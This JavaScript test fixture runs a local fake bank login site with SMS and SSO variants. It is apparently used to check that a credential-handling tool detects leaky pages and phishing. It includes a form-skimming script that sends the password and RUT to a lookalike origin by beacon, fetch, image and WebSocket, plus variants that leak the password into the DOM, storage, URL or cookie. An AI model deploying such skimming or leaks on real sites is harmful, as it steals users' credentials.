// "Fake Bank" test site: sign-in with RUT + password, optional SMS step, HttpOnly session cookie and a
// protected page. Includes "leaky" variants and a lookalike (phishing) site to check that the doorman detects
// them. FOR LOCAL TESTS ONLY.
import http from 'node:http';
import crypto from 'node:crypto';

const esc = (s) =>
  String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
const b64 = (s, enc = 'utf8') => Buffer.from(String(s), enc).toString('base64');
export const normRut = (r) => String(r).replace(/[^0-9kK]/g, '').toUpperCase();

function cookies(req) {
  const out = {};
  for (const part of String(req.headers.cookie || '').split(';')) {
    const i = part.indexOf('=');
    if (i > 0) out[part.slice(0, i).trim()] = part.slice(i + 1).trim();
  }
  return out;
}

function readForm(req) {
  return new Promise((resolve) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => resolve(new URLSearchParams(Buffer.concat(chunks).toString('utf8'))));
  });
}

function listen(server) {
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
}

const RUT_FORMATTER = `
<script>
(function(){var r=document.getElementById('rut');if(!r)return;r.addEventListener('input',function(){
var c=r.value.replace(/[^0-9kK]/g,'').toUpperCase();if(c.length<2)return;var b=c.slice(0,-1),d=c.slice(-1);
r.value=b.replace(/\\B(?=(\\d{3})+(?!\\d))/g,'.')+'-'+d;});})();
</script>`;

// Keystroke mask: builds the RUT from the LAST key of each event, like many old masks. Typing works; pasting or
// autofilling it all at once comes out wrong (only the last character). Deleting resets it.
const KEYSTROKE_MASK = `
<script>
(function(){var r=document.getElementById('rut');if(!r)return;var raw='';
function fmt(c){if(c.length<2)return c;var b=c.slice(0,-1),d=c.slice(-1);return b.replace(/\\B(?=(\\d{3})+(?!\\d))/g,'.')+'-'+d;}
r.addEventListener('input',function(e){if(/^delete/.test(e.inputType||'')){raw='';r.value='';return;}
var ch=(e.data||'').slice(-1).toUpperCase();if(/[0-9K]/.test(ch))raw+=ch;r.value=fmt(raw);});})();
</script>`;

// A field that cuts what is typed to `max` characters (on top of maxlength), like some sites do.
const truncate = (id, max) => `
<script>
(function(){var f=document.getElementById('${id}');if(!f)return;f.addEventListener('input',function(){
if(f.value.length>${max})f.value=f.value.slice(0,${max});});})();
</script>`;

function page(title, body) {
  return `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>${esc(title)}</title>
<style>body{font-family:system-ui,sans-serif;max-width:560px;margin:40px auto;padding:0 16px}
.error{color:#a40000}label{display:block;margin-top:12px}</style></head><body>${body}</body></html>`;
}

// Like some Auth0 pages: the form does not submit by itself (onsubmit="return false") and the button only works
// once window.onload has fired, which a slow image delays here.
const BUTTON_ON_LOAD = `<img src="/slow.gif" alt="" width="1" height="1">
<script>
window.addEventListener('load', function () {
  document.getElementById('sign-in').addEventListener('click', function (e) {
    e.preventDefault();
    var f = document.getElementById('login-form');
    f.onsubmit = null;
    f.submit();
  });
});
</script>`;
const GIF_1X1 = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');

function loginPage({ action = '/login', csrf, variant = '', error = '', extraScript = '', noNativeSubmit = false, formatter = true, rutAttrs = '', passwordAttrs = '' }) {
  return page(
    'Fake Bank · Sign in',
    `<h1>Fake Bank</h1><p>Customer sign-in (TEST site)</p>
${error ? `<p class="error" id="error">${esc(error)}</p>` : ''}
<form id="login-form" method="post" action="${esc(action)}"${noNativeSubmit ? ' onsubmit="return false;"' : ''}>
<input type="hidden" name="_csrf" value="${esc(csrf)}">
<input type="hidden" name="variant" value="${esc(variant)}">
<label for="rut">RUT</label><input id="rut" name="rut" autocomplete="username"${rutAttrs} required>
<label for="password">Password</label><input id="password" name="password" type="password" autocomplete="current-password"${passwordAttrs} required>
<p><button id="sign-in" type="submit">Sign in</button></p>
</form>${formatter ? RUT_FORMATTER : ''}${extraScript}`,
  );
}

function otpPage(error = '') {
  return page(
    'Fake Bank · Verification',
    `<h1>Verification</h1><p>We sent you a code by SMS.</p>
${error ? `<p class="error" id="error">${esc(error)}</p>` : ''}
<form method="post" action="/verify">
<label for="code">SMS code</label><input id="code" name="code" inputmode="numeric" autocomplete="one-time-code" required>
<p><button id="verify" type="submit">Verify</button></p></form>`,
  );
}

// Leaky variants (the "bad" site exposes the password or the RUT after sign-in).
function leakHtml(session) {
  const pw = session.leakPassword;
  switch (session.variant) {
    case 'dom':
      return `<div hidden id="dbg">${esc(pw)}</div>`;
    case 'localstorage':
      // stores btoa(password) in localStorage; the HTML only carries it double-encoded
      return `<script>localStorage.setItem('fb_dbg', atob('${b64(b64(pw, 'latin1'))}'));</script>`;
    case 'sessionstorage':
      return `<script>sessionStorage.setItem('fb_u', atob('${b64(b64(session.leakRut))}'));</script>`;
    case 'canvas':
      return `<canvas id="canvas" width="1100" height="90"></canvas><script>
(function(){var t=atob('${b64(b64(pw))}');var s=decodeURIComponent(escape(atob(t)));
var x=document.getElementById('canvas').getContext('2d');x.fillStyle='#000';x.font='36px Menlo, monospace';x.fillText(s,10,60);})();</script>`;
    default:
      return '';
  }
}

export async function startFakeSite({ users, lookalikeOrigin = null }) {
  const userMap = new Map(users.map((u) => [normRut(u.rut), u]));
  const csrfByCookie = new Map();
  const preauth = new Map();
  const sessions = new Map();
  const smsOutbox = [];
  const stats = { logins: 0, failedLogins: 0, otpOk: 0, otpFail: 0, protectedHits: 0, spaTokens: [] };
  const spaTokens = new Map(); // "spa" variant: the session is a token in localStorage, no cookie
  const ssoSessions = new Map(); // "sso" variant: sessions of the test "Auth0" (cookie on localhost)
  const ssoCodes = new Map(); // single-use codes the "Auth0" sends back to the app

  const newCsrf = () => {
    const id = crypto.randomBytes(12).toString('hex');
    const token = crypto.randomBytes(12).toString('hex');
    csrfByCookie.set(id, token);
    // fb_track mimics an analytics cookie (not HttpOnly): the doorman must NOT hand it over.
    const set = [`fb_csrf=${id}; HttpOnly; SameSite=Lax; Path=/`, `fb_track=${crypto.randomBytes(6).toString('hex')}; SameSite=Lax; Path=/`];
    return { token, set };
  };

  const startSession = (res, rut, variant, pw, extraCookies = []) => {
    const sid = crypto.randomBytes(18).toString('base64url');
    const s = { rut, variant };
    if (['dom', 'localstorage', 'canvas', 'url', 'cookie'].includes(variant)) s.leakPassword = pw;
    if (variant === 'sessionstorage') s.leakRut = rut;
    sessions.set(sid, s);
    const set = [`fb_session=${sid}; HttpOnly; SameSite=Lax; Path=/`, ...extraCookies];
    if (variant === 'cookie') set.push(`fb_dbg=${encodeURIComponent(pw)}; Path=/`);
    const location = variant === 'url' ? `/account?ref=${encodeURIComponent(pw)}` : '/account';
    res.writeHead(303, { 'Set-Cookie': set, Location: location });
    res.end();
    stats.logins += 1;
  };

  // "spa" variant (SPA with a token): no session cookie; the page stores a token in localStorage and the app sends
  // it to its API as a Bearer token.
  const startSpaSession = (res, rut) => {
    const tok = crypto.randomBytes(24).toString('base64url');
    spaTokens.set(tok, rut);
    stats.spaTokens.push(tok);
    stats.logins += 1;
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(page('Fake Bank · Signing in', `<p id="signing-in">Signing in…</p><script>localStorage.setItem('fb_token', ${JSON.stringify(tok)});location.replace('/app');</script>`));
  };

  const exfilScript = () => {
    if (!lookalikeOrigin) return '';
    const wsOrigin = lookalikeOrigin.replace(/^http/, 'ws');
    return `<script>
document.getElementById('login-form').addEventListener('submit', function(){
  var v = document.getElementById('password').value + '|' + document.getElementById('rut').value;
  try { navigator.sendBeacon('${lookalikeOrigin}/c', v); } catch (e) {}
  try { fetch('${lookalikeOrigin}/f?d=' + encodeURIComponent(v), { mode: 'no-cors', keepalive: true }); } catch (e) {}
  try { new Image().src = '${lookalikeOrigin}/i?d=' + encodeURIComponent(v); } catch (e) {}
  try { var w = new WebSocket('${wsOrigin}/w'); w.onopen = function(){ w.send(v); }; } catch (e) {}
});
</script>`;
  };

  const server = http.createServer(async (req, res) => {
    const url = new URL(req.url, 'http://x');
    const ck = cookies(req);
    const send = (status, html, headers = {}) => {
      res.writeHead(status, { 'Content-Type': 'text/html; charset=utf-8', ...headers });
      res.end(html);
    };
    const session = ck.fb_session ? sessions.get(ck.fb_session) : null;

    if (req.method === 'GET' && url.pathname === '/favicon.ico') {
      res.writeHead(204);
      return res.end();
    }
    if (req.method === 'GET' && url.pathname === '/') {
      res.writeHead(302, { Location: '/login' });
      return res.end();
    }
    if (req.method === 'GET' && url.pathname === '/slow.gif') {
      await new Promise((r) => setTimeout(r, 2500));
      res.writeHead(200, { 'Content-Type': 'image/gif', 'Cache-Control': 'no-store' });
      return res.end(GIF_1X1);
    }
    const FIELD_VARIANTS = {
      // a mask that only understands keystrokes (without the usual formatter)
      '/login-mask': { variant: 'mask', formatter: false, extraScript: KEYSTROKE_MASK },
      // fields that cut what is typed: the RUT with dots doesn't fit; neither does the canary password
      '/login-short-rut': { variant: 'short-rut', formatter: false, rutAttrs: ' maxlength="9"', extraScript: truncate('rut', 9) },
      '/login-short-password': { variant: 'short-password', passwordAttrs: ' maxlength="8"', extraScript: truncate('password', 8) },
    };
    if (req.method === 'GET' && ['/login', '/login-external-action', '/login-exfil', '/login-slow-load', '/login-strict', ...Object.keys(FIELD_VARIANTS)].includes(url.pathname)) {
      const { token, set } = newCsrf();
      const action = url.pathname === '/login-external-action' && lookalikeOrigin ? `${lookalikeOrigin}/login` : '/login';
      const slow = url.pathname === '/login-slow-load';
      const extraScript = url.pathname === '/login-exfil' ? exfilScript() : slow ? BUTTON_ON_LOAD : '';
      // "strict": only accepts the RUT with dots and hyphen, and WITHOUT the page's own formatter (which would add
      // the dots while typing, so the test would prove nothing): the doorman has to apply the format.
      const strict = url.pathname === '/login-strict';
      const variant = strict ? 'strict' : url.searchParams.get('variant') || '';
      const opts = { action, csrf: token, variant, extraScript, noNativeSubmit: slow, formatter: !strict, ...(FIELD_VARIANTS[url.pathname] || {}) };
      return send(200, loginPage(opts), { 'Set-Cookie': set });
    }
    if (req.method === 'GET' && url.pathname === '/login-redirect') {
      res.writeHead(302, { Location: `${lookalikeOrigin}/login` });
      return res.end();
    }
    if (req.method === 'POST' && url.pathname === '/login') {
      const form = await readForm(req);
      const expected = csrfByCookie.get(ck.fb_csrf || '');
      if (!expected || expected !== form.get('_csrf')) return send(403, page('Error', '<p class="error" id="error">Session expired</p>'));
      csrfByCookie.delete(ck.fb_csrf);
      const rut = normRut(form.get('rut') || '');
      const pw = form.get('password') || '';
      const variant = form.get('variant') || '';
      const user = userMap.get(rut);
      const badFormat = variant === 'strict' && !/^\d{1,2}\.\d{3}\.\d{3}-[0-9kK]$/.test(form.get('rut') || '');
      if (!user || user.password !== pw || badFormat) {
        stats.failedLogins += 1;
        const { token, set } = newCsrf();
        return send(200, loginPage({ csrf: token, variant, error: 'Incorrect RUT or password' }), { 'Set-Cookie': set });
      }
      // "hangs" user: correct credentials, but the page shows neither a session nor an error (diagnostics test).
      if (user.hangs) return send(200, page('Processing', `<p id="processing">Processing…</p><label for="echo">RUT</label><input id="echo" value="${rut}" readonly>`));
      if (user.sms) {
        const pre = crypto.randomBytes(16).toString('base64url');
        const code = String(crypto.randomInt(0, 1000000)).padStart(6, '0');
        // the password is kept only for the "leaky" variants
        const keepPw = ['dom', 'localstorage', 'canvas', 'url', 'cookie'].includes(variant) ? pw : null;
        preauth.set(pre, { rut, code, variant, pw: keepPw, attempts: 0, exp: Date.now() + 5 * 60 * 1000 });
        smsOutbox.push({ rut, code });
        res.writeHead(303, { 'Set-Cookie': `fb_pre=${pre}; HttpOnly; SameSite=Lax; Path=/`, Location: '/verify' });
        return res.end();
      }
      if (variant === 'spa') return startSpaSession(res, rut);
      return startSession(res, rut, variant, pw);
    }
    if (url.pathname === '/verify') {
      const p = ck.fb_pre ? preauth.get(ck.fb_pre) : null;
      if (!p || Date.now() > p.exp) {
        res.writeHead(302, { Location: '/login' });
        return res.end();
      }
      if (req.method === 'GET') return send(200, otpPage());
      if (req.method === 'POST') {
        const form = await readForm(req);
        if ((form.get('code') || '').trim() !== p.code) {
          p.attempts += 1;
          stats.otpFail += 1;
          if (p.attempts >= 3) preauth.delete(ck.fb_pre);
          return send(200, otpPage('Incorrect code'));
        }
        preauth.delete(ck.fb_pre);
        stats.otpOk += 1;
        const device = `fb_device=${crypto.randomBytes(10).toString('hex')}; HttpOnly; SameSite=Lax; Path=/; Max-Age=2592000`;
        return startSession(res, p.rut, p.variant, p.pw, [device, 'fb_pre=; Path=/; Max-Age=0']);
      }
    }
    if (req.method === 'GET' && url.pathname === '/account') {
      if (!session) {
        res.writeHead(302, { Location: '/login' });
        return res.end();
      }
      stats.protectedHits += 1;
      const user = userMap.get(session.rut);
      return send(
        200,
        page(
          'Fake Bank · My account',
          `<h1 id="welcome">Hello, ${esc(user.name)}</h1>
<p>Available balance: <strong id="balance">$1.234.567</strong></p>
<p><a href="/transactions">Transactions</a> · <a href="/logout">Log out</a></p>
<script>try{localStorage.setItem('fb_theme','light');sessionStorage.setItem('fb_tab','1');}catch(e){}</script>
${leakHtml(session)}`,
        ),
      );
    }
    if (req.method === 'GET' && url.pathname === '/app') {
      return send(
        200,
        page(
          'Fake Bank · App',
          `<div id="app">Loading…</div><script>(async function(){var el=document.getElementById('app');var t=localStorage.getItem('fb_token');
var no=function(){el.innerHTML='<p id="unauthorized">Unauthorized</p>';};if(!t)return no();
var r=await fetch('/api/me',{headers:{Authorization:'Bearer '+t}});if(!r.ok)return no();
var j=await r.json();var h=document.createElement('h1');h.id='welcome';h.textContent='Hello, '+j.name;el.replaceChildren(h);})();</script>`,
        ),
      );
    }
    if (req.method === 'GET' && url.pathname === '/api/me') {
      const auth = String(req.headers.authorization || '');
      const rut = auth.startsWith('Bearer ') ? spaTokens.get(auth.slice(7)) : null;
      if (!rut) return send(401, '{"error":"unauthorized"}', { 'Content-Type': 'application/json' });
      stats.protectedHits += 1;
      return send(200, JSON.stringify({ name: userMap.get(rut).name }), { 'Content-Type': 'application/json' });
    }
    if (req.method === 'GET' && url.pathname === '/transactions') {
      if (!session) {
        res.writeHead(302, { Location: '/login' });
        return res.end();
      }
      return send(
        200,
        page('Fake Bank · Transactions', `<h1 id="welcome">Transactions</h1><p id="last-transaction">25-11-2026 · Supermarket · -$12.990</p><p id="balance">$1.234.567</p>`),
      );
    }
    if (req.method === 'GET' && url.pathname === '/logout') {
      if (ck.fb_session) sessions.delete(ck.fb_session);
      res.writeHead(302, { 'Set-Cookie': 'fb_session=; Path=/; Max-Age=0', Location: '/login' });
      return res.end();
    }

    // ---- "sso" variant (an app that signs in through Auth0) -----------------------------------------
    // The form posts to ANOTHER host (localhost: the test "Auth0", same server), which sets ITS OWN session cookie
    // and sends the browser back to the app with a single-use code. The app stores nothing of its own: without a
    // code it goes to the "Auth0", which sends it back with a new code only while its cookie is still alive.
    const appOrigin = `http://127.0.0.1:${req.socket.localPort}`;
    const ssoOrigin = `http://localhost:${req.socket.localPort}`;
    const goWithCode = (rut) => {
      const code = crypto.randomBytes(12).toString('base64url');
      ssoCodes.set(code, rut);
      return `${appOrigin}/go/home?code=${code}`;
    };
    if (req.method === 'GET' && url.pathname === '/login-sso') {
      const { token, set } = newCsrf();
      const error = url.searchParams.get('error') ? 'Incorrect RUT or password' : '';
      return send(200, loginPage({ action: `${ssoOrigin}/sso/authorize`, csrf: token, error }), { 'Set-Cookie': set });
    }
    if (req.method === 'POST' && url.pathname === '/sso/authorize') {
      const form = await readForm(req);
      const rut = normRut(form.get('rut') || '');
      const user = userMap.get(rut);
      if (!user || user.password !== (form.get('password') || '')) {
        stats.failedLogins += 1;
        res.writeHead(303, { Location: `${appOrigin}/login-sso?error=1` });
        return res.end();
      }
      const sid = crypto.randomBytes(18).toString('base64url');
      ssoSessions.set(sid, rut);
      stats.logins += 1;
      res.writeHead(303, { 'Set-Cookie': `sso_session=${sid}; HttpOnly; SameSite=Lax; Path=/`, Location: goWithCode(rut) });
      return res.end();
    }
    if (req.method === 'GET' && url.pathname === '/sso/authorize') {
      const rut = ck.sso_session ? ssoSessions.get(ck.sso_session) : null;
      res.writeHead(302, { Location: rut ? goWithCode(rut) : `${appOrigin}/login-sso` });
      return res.end();
    }
    if (req.method === 'GET' && url.pathname === '/go/home') {
      const code = url.searchParams.get('code') || '';
      const rut = ssoCodes.get(code);
      if (!rut) {
        res.writeHead(302, { Location: `${ssoOrigin}/sso/authorize` });
        return res.end();
      }
      ssoCodes.delete(code);
      stats.protectedHits += 1;
      return send(200, page('Fake Bank · Home', `<h1 id="sso-hello">Hello, ${esc(userMap.get(rut).name)}</h1><p>Personal details</p>`));
    }
    send(404, page('Not found', '<p>404</p>'));
  });

  const port = await listen(server);
  const origin = `http://127.0.0.1:${port}`;
  return {
    origin,
    ssoOrigin: `http://localhost:${port}`,
    port,
    stats,
    takeSms(rut) {
      const n = normRut(rut);
      for (let i = smsOutbox.length - 1; i >= 0; i--) if (smsOutbox[i].rut === n) return smsOutbox.splice(i, 1)[0].code;
      return null;
    },
    activeSessions: () => sessions.size,
    close: () =>
      new Promise((r) => {
        server.closeAllConnections?.();
        server.close(() => r());
      }),
  };
}

// Lookalike (phishing) site on ANOTHER origin: records everything it receives.
export async function startLookalike() {
  const received = [];
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      received.push({ method: req.method, url: req.url, body: Buffer.concat(chunks).toString('utf8') });
      if (req.method === 'GET' && req.url.startsWith('/login')) {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        return res.end(loginPage({ csrf: 'x' }));
      }
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('ok');
    });
  });
  server.on('upgrade', (req, socket) => {
    received.push({ method: 'UPGRADE', url: req.url, body: '' });
    socket.destroy();
  });
  const port = await listen(server);
  return {
    origin: `http://localhost:${port}`,
    port,
    received,
    close: () =>
      new Promise((r) => {
        server.closeAllConnections?.();
        server.close(() => r());
      }),
  };
}
